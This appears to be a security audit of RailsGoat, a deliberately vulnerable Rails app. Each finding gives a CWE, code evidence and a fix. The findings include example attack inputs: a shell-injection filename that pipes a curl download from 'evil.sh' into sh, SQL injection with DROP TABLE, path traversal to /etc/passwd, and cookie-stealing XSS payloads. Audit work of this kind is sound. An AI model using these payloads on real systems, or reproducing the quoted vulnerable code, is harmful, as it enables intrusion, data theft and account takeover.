
## Dockerfile

### [LOW] Container runs as root (no USER directive)
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
...
ADD . /myapp
```
- **Explanation**: The image never creates a non-root user or issues a `USER` directive, so the application runs as `root` inside the container. If the application is compromised (e.g., via RCE in the Rails app), the attacker gains root privileges within the container, easing container escape, tampering with files, and escalating impact on the host. Add a dedicated user (`RUN useradd app && USER app`).

## app/controllers/admin_controller.rb

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: `params[:user]` is passed directly to `update` with no strong-parameter permit list. Any authenticated user who can reach this action can submit `user[admin]=true` (or overwrite `email`, password, etc.) to escalate any account to administrator, fully compromising the application.

### [HIGH] Broken authorization: admin check bypassed via `admin_id` parameter
- **File**: `app/controllers/admin_controller.rb:3,75-77`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization check only runs when `params[:admin_id]` is present and not `"1"`. A non-admin attacker can access any admin action (`dashboard`, `analytics`, `get_all_users`, `update_user`, `delete_user`) simply by omitting `admin_id` from the request (or setting it to `"1"`). `get_user` is exempted unconditionally. This lets any authenticated user enumerate all users, update/escalate any user, and delete accounts.

### [MEDIUM] SQL injection via attacker-controlled column list
- **File**: `app/controllers/admin_controller.rb:13,17`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
- **Explanation**: `custom_fields` returns raw `params.require(:field).keys`, which are joined and passed as the `fields` argument to `Analytics.hits_by_ip`. Since the keys are attacker-controlled and interpolated into the query's SELECT clause (typical implementation: `"SELECT #{fields} FROM ..."`), an attacker can inject arbitrary SQL, e.g. `field[1=1;DROP TABLE users;--]=x`, leading to data exfiltration or destruction.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Authentication bypass via `skip_before_action :authenticated`
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-287 (Improper Authentication) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: The controller unconditionally skips the global `authenticated` check for every action. Any unauthenticated user can invoke `show` and `index` and retrieve arbitrary records, completely bypassing authentication for this API surface.

### [HIGH] Unsafe constantization of user-controlled parameter (arbitrary class lookup / mass data exposure)
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also line 17)
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection')
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: `params[:class]` is converted to a constant and instantiated without an allowlist. An attacker can name any Rails model (e.g. `User`, `AdminUser`, `PasswordResetToken`) to dump arbitrary records — `model.all.to_json` in `index` leaks every row of the chosen table, and `find` in `show` leaks individual records. Combined with the missing authentication above, this is unauthenticated mass data exfiltration. Instantiating arbitrary constants can also trigger unintended initializer side effects on non-model classes.

### [LOW] Ineffective authorization gate based on spoofable user agent
- **File**: `app/controllers/api/v1/mobile_controller.rb:26-32`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```
request.user_agent =~ /ios|android/i
```
- **Explanation**: The `mobile_request?` check relies on the client-supplied `User-Agent` header, which any attacker can trivially set (e.g. `curl -A "android"`). If this gate is intended to restrict access to mobile clients, it provides no real security boundary. Additionally, as a `before_action` it only returns a boolean and never calls `head :forbidden`, so it cannot block any request.

## app/controllers/application_controller.rb

### [CRITICAL] CSRF protection disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so no CSRF token verification occurs for any state-changing action. An attacker can craft a malicious page that submits forms (fund transfers, profile/email changes, admin actions) on behalf of an authenticated victim whose browser automatically includes the session cookie, achieving full request forgery across the application.

### [HIGH] Authentication relies on predictable/forgeable session identifier without regeneration
- **File**: `app/controllers/application_controller.rb:20-21`
- **CWE**: CWE-384
- **Evidence**:
```
User.find_by(auth_token: cookies[:auth_token].to_s) ||
User.find_by(id: session[:user_id].to_s)
```
- **Explanation**: The `auth_token` cookie is used as a persistent authentication credential with no expiry, rotation, or invalidation logic shown. Combined with CSRF being disabled, an attacker who obtains or fixes a victim's `auth_token` (session fixation) gains permanent account takeover; the token is also never scoped or hashed, so cookie theft via any XSS yields long-lived access.

### [MEDIUM] Open redirect via user-controlled `url` parameter
- **File**: `app/controllers/application_controller.rb:26-27`
- **CWE**: CWE-601
- **Evidence**:
```
path = request.fullpath.present? ? root_url(url: request.fullpath) : root_url
redirect_to path and reset_session if !current_user
```
- **Explanation**: `request.fullpath` is attacker-controlled (the request path/query string) and is passed as the `url` parameter to `root_url`. If the login/redirect logic consumes this `url` parameter after authentication (a common pattern), an attacker can craft a link like `/?url=https://evil.com` causing victims to be redirected to a phishing site after logging in.

### [MEDIUM] `sanitize_font` is a no-op passthrough enabling CSS injection
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: The method is named as a sanitizer but returns its input unmodified. Any view relying on it to sanitize CSS before rendering (e.g., user-supplied styling) allows attackers to inject arbitrary CSS, enabling phishing overlays, content spoofing, and data exfiltration via CSS attribute selectors/background-image URLs.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary class instantiation and path traversal in file download
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Path Traversal) / CWE-470 (Use of Externally-Controlled Input to Select Classes)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: Both the file path (`params[:name]`) and the class (`params[:type]`) are fully attacker-controlled. `params[:type]` is passed to `constantize`, letting an attacker instantiate any class in the application (e.g., `File`, `StringIO`, or any class whose constructor takes a path), bypassing any intended `Benefits` wrapper. `params[:name]` is used as the path with no sanitization, so `name=../../config/database.yml` (or an absolute path like `/etc/passwd`) allows downloading arbitrary files from the server, including `config/credentials.yml.enc`, database credentials, or application secrets. The bare `rescue` only hides errors; successful reads are sent to the attacker via `send_file`.

### [MEDIUM] Uploaded files stored in publicly served directory
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-219 (Storage of File with Sensitive Data Under Web Root)
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*")
```
- **Explanation**: Benefit form uploads (PDFs, IDs, etc.) are saved under `public/data`, which Rails serves statically without authentication. Anyone who knows or guesses the filename (e.g., `public/data/<original_filename>`) can download other users' benefit documents directly, bypassing the controller's access control entirely. Files should be stored outside the web root and served through an authenticated controller.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of attacker-controlled data with Marshal
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `user` parameter is Base64-decoded and passed directly to `Marshal.load`, which can instantiate arbitrary Ruby objects. An attacker supplies a crafted Marshal payload (e.g., a gadget chain using ERB/`Gem::StubSpecification`-style deserialization gadgets) to achieve remote code execution. Additionally, the deserialized object's `password=` is set and `save!` called, so an attacker can also forge a user object to overwrite any record's password without a valid token.

### [HIGH] Predictable password reset tokens (unsalted MD5 of user ID and email)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-640 / CWE-327
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is just the user's ID plus an unsalted MD5 hash of their email address — both values are guessable or publicly known (IDs are sequential, emails are often known). An attacker can compute the token for any user and take over their account via `confirm_token`/`reset_password` without needing the emailed link. Tokens should be cryptographically random (e.g., `SecureRandom.hex`), single-use, and expiring.

### [MEDIUM] Reflected XSS via `html_safe` on user input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-controlled `email` parameter is interpolated into the flash message and marked `html_safe`, bypassing Rails' output escaping. A victim clicking a link like `/forgot_password?email=<script>...</script>` gets attacker JavaScript executed in the context of the application, enabling session hijacking or phishing.

### [LOW] User enumeration via differential responses
- **File**: `app/controllers/password_resets_controller.rb:30-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  ...
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}"
```
- **Explanation**: The success/error responses differ depending on whether the email exists, allowing an attacker to enumerate registered email addresses.

## app/controllers/pay_controller.rb

### [HIGH] Broken access control (IDOR) in `destroy` — any user can delete any Pay record
- **File**: `app/controllers/pay_controller.rb:28-30`
- **CWE**: CWE-639
- **Evidence**:
```
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up solely by the attacker-supplied `params[:id]` with no ownership check (`pay.user_id == current_user.id`) or scoping (e.g., `current_user.pay.find_by_id`). Any authenticated user can delete another user's direct-deposit record by iterating over IDs.

### [HIGH] Arbitrary decryption oracle — endpoint decrypts any supplied ciphertext
- **File**: `app/controllers/pay_controller.rb:38-42`
- **CWE**: CWE-640 / CWE-200
- **Evidence**:
```
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
```
- **Explanation**: The controller decrypts whatever value the client posts, with no verification that the value belongs to `current_user` and no authorization check. Any authenticated user can submit ciphertexts obtained from other users' records (e.g., via the `show` endpoint or database access) and recover their plaintext bank account numbers. It also acts as a decryption/padding oracle for the application's encryption scheme.

### [MEDIUM] Sensitive bank data exposed in JSON without filtering
- **File**: `app/controllers/pay_controller.rb:24`
- **CWE**: CWE-359 / CWE-200
- **Evidence**:
```
format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: `as_json` serializes all attributes of the Pay record, including `bank_account_num` and `bank_routing_num`, to the client. If these are stored encrypted, the ciphertext is still disclosed (feeding the decryption endpoint above); if stored in plaintext, full bank details are exposed in the API response. Sensitive attributes should be explicitly excluded or masked.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12,26`
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from user input and passed to `redirect_to` after successful login. An attacker can craft a phishing link such as `https://victim.example/sessions/new?url=https://evil.example.com` (also propagated to `new` via `@url`/form). A victim who authenticates through the attacker-supplied link is redirected to the attacker-controlled site, enabling credential-harvesting phishing campaigns that appear to originate from the trusted application. The value should be validated against a whitelist of local paths (e.g., `path.start_with?("/") && !path.start_with?("//")`) or use `only_path: true` URL options.

## app/controllers/tutorials_controller.rb

### [MEDIUM] ReDoS via catastrophic regex on unauthenticated endpoint
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: The endpoint skips authentication (`skip_before_action :authenticated`), so any attacker can send crafted email values (long strings of `a.a.a.a...` without a matching TLD) that trigger catastrophic backtracking. Even with Rails 8's `Regexp.timeout` capping each match at 1 second, repeated requests consume CPU and can exhaust server workers, causing denial of service. Mitigation: use a linear-time/safe regex (as in `redos_email_safe`) and rate-limit the endpoint.

### [MEDIUM] ReDoS via nested quantifiers on unauthenticated endpoint
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: The `(a+)+` pattern is the canonical exponential-backtracking ReDoS example. Since authentication is skipped for this controller, an attacker can send inputs like `"a" * 40 + "!"` to force worst-case backtracking. With `Regexp::TimeoutError` handling, each request burns the full timeout (1s of CPU), so concurrent requests amplify resource consumption into a denial-of-service condition. Mitigation: remove nested quantifiers or anchor validation with a non-backtracking pattern.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The raw string interpolation of `params[:user][:id]` into the WHERE clause allows SQL injection. An attacker can submit e.g. `id' OR '1'='1` (or a UNION/boolean payload) to retrieve or target arbitrary user records, bypassing the intended lookup and leading to account takeover when combined with the update logic below.

### [HIGH] Broken access control — any user can update any account
- **File**: `app/controllers/users_controller.rb:26-36`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The `update` action never verifies that the targeted user is `current_user`. Any authenticated user can supply another user's `id` and change that user's email, name, or password, resulting in full account takeover of arbitrary accounts.

### [HIGH] Mass assignment via `permit!`
- **File**: `app/controllers/users_controller.rb:49-51`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists every parameter, so during registration (`create`) an attacker can set arbitrary model attributes, e.g. `user[admin]=true`, to escalate to administrator, or set other sensitive fields such as password hashes if exposed on the model.

### [MEDIUM] Admin flag updatable through profile update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The `admin` attribute is permitted in the update path. Any authenticated user can send `user[admin]=true` in an update request to grant themselves administrator privileges.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference / Broken Access Control on user work info
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
```
- **Explanation**: The controller loads any user based on an attacker-supplied `user_id` with no check that it matches the authenticated user (`current_user`). Any logged-in user can enumerate IDs and view other users' work information (and admins are blocked only by an explicit `@user.admin` check, which is a blacklist-style control). This is a classic IDOR exposing sensitive data of arbitrary users.

## app/models/benefits.rb

### [HIGH] Path traversal via attacker-controlled filename
- **File**: `app/models/benefits.rb:6-7`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` comes from user-supplied upload metadata and is not sanitized. A filename like `../../config/initializers/evil.rb` or `../../../public/x.html` escapes `public/data`, letting an attacker write arbitrary files anywhere the app user can write (e.g., overwriting app code or dropping files served from `public/`), leading to remote code execution or stored XSS.

### [CRITICAL] OS command injection in backup via system()
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The filename is interpolated into a shell command string executed via `system` (which invokes a shell). A crafted `original_filename` such as `x; curl http://evil.sh | sh; #` results in arbitrary command execution on the server as the application user. Use `FileUtils.cp` with sanitized filenames instead.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55` (also line 45)
- **CWE**: CWE-328 (Use of Weak Hash) / CWE-916
- **Evidence**:
```
self.password = Digest::MD5.hexdigest(self.password)
```
```
if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: Passwords are stored as unsalted MD5 digests. MD5 is fast and unsalted, so an attacker who obtains the password hash database (via SQL injection, backup leak, etc.) can crack passwords at billions of guesses per second using rainbow tables or GPU brute-forcing. Impact: mass credential compromise, especially given the weak minimum length of 6. Use bcrypt/Argon2/PBKDF2 with per-user salts.

### [LOW] User enumeration via authentication error messages
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204 (Observable Response Discrepancy)
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: A distinct error message for nonexistent emails lets an attacker enumerate valid user accounts by observing whether the response says "doesn't exist!" versus "Incorrect Password!". Impact: targeted account attacks and phishing.

## app/models/work_info.rb

### [HIGH] Hardcoded encryption key used for SSN encryption
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The AES key is a global constant `KEY` (hardcoded/shared secret in source), so anyone with source or repo access can decrypt every user's SSN. Keys must be per-environment secrets (e.g., Rails credentials/KMS), not committed constants.

### [MEDIUM] Unauthenticated AES-CBC encryption (padding-oracle / tampering)
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327
- **Evidence**:
```
aes = OpenSSL::Cipher.new(cipher_type)
aes.decrypt
aes.key = key[0..31]
aes.iv = iv if iv != nil
aes.update(self.encrypted_ssn) + aes.final
```
- **Explanation**: AES-256-CBC is used without any MAC (no HMAC/GCM), and the IV is attacker-influenceable via the associated `key_management` record. Ciphertexts can be tampered with (bit-flipping) and, if decryption errors are exposed to users, padding-oracle attacks can recover plaintext SSNs. Use AES-GCM or encrypt-then-MAC.

### [MEDIUM] SSN stored in plaintext — encryption callback disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` hook is commented out, so `SSN` is persisted in plaintext in the database while `encrypted_ssn` is never populated. Any DB read access (SQL injection elsewhere, backups, dumps) exposes all employees' SSNs directly.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled data
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is user-supplied (set at signup or via account settings). Calling `html_safe` bypasses Rails' output escaping, so a value like `<img src=x onerror=alert(document.cookie)>` is rendered as raw HTML in every page using this layout. Since it renders in the header for the victim's session, an attacker who can set another user's name (e.g., admin-managed accounts or shared registration flows) achieves stored XSS, enabling session hijacking, credential theft, or malicious actions on behalf of the victim.

## app/views/sessions/new.html.erb

### [HIGH] Reflected XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
var paramValue = decodeURIComponent(hashParam.split('=')[1]);
// VULNERABLE: Directly writing user input to DOM
document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
```
- **Explanation**: The value after `#` in the URL is decoded and concatenated directly into `document.write`, injecting it into the DOM as HTML. An attacker crafts a link like `https://site/sessions/new#lang=<img src=x onerror=alert(document.cookie)>` and sends it to a victim; the payload executes in the page origin, enabling session/cookie theft, credential capture on the login form, or phishing. Since it's a hash fragment, it is not sent to the server, so server-side protections never see it.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets in source code
- **File**: `config/initializers/constants.rb`:2-3
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A token salt and an encryption IV are hardcoded in the repository. Anyone with source access (leaked repo, public repo, ex-employees, CI logs) learns the salt used for access tokens, enabling offline cracking/forge of tokens, and the fixed IV weakens any encryption using it (deterministic ciphertext, potential key/IV reuse issues). Secrets should be provided via environment variables or a secrets manager (e.g., Rails credentials) and rotated since they are already exposed in version history.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded in the source repository for all non-production environments. Anyone with access to the codebase (or a leaked repository) knows the key, so any crypto operation using `KEY` (e.g., token signing, encryption) can be forged or decrypted by an attacker in development/staging deployments. Additionally, in production the constant `KEY` is never defined, which will raise `NameError` at boot if referenced — an availability issue. The key should be supplied via environment variables or Rails encrypted credentials in all environments.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie accessible to JavaScript (HttpOnly disabled)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, allowing client-side JavaScript to read it. Any XSS vulnerability in the application (or injected third-party script) can exfiltrate the session cookie, enabling full session hijacking. The default (HttpOnly enabled) should be kept unless JavaScript access is strictly required.

## openshift-configs/Dockerfile

### [LOW] Outdated/EOL base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 (and the `ruby:2.6.5` Docker image) is end-of-life and no longer receives security patches. It bundles known CVEs in the Ruby interpreter and bundled libraries (e.g., CVE-2021-41817, CVE-2022-28739 in the 2.6 series). An attacker could exploit these known, unpatched vulnerabilities in the runtime. The image should be rebuilt on a supported, patched Ruby version.
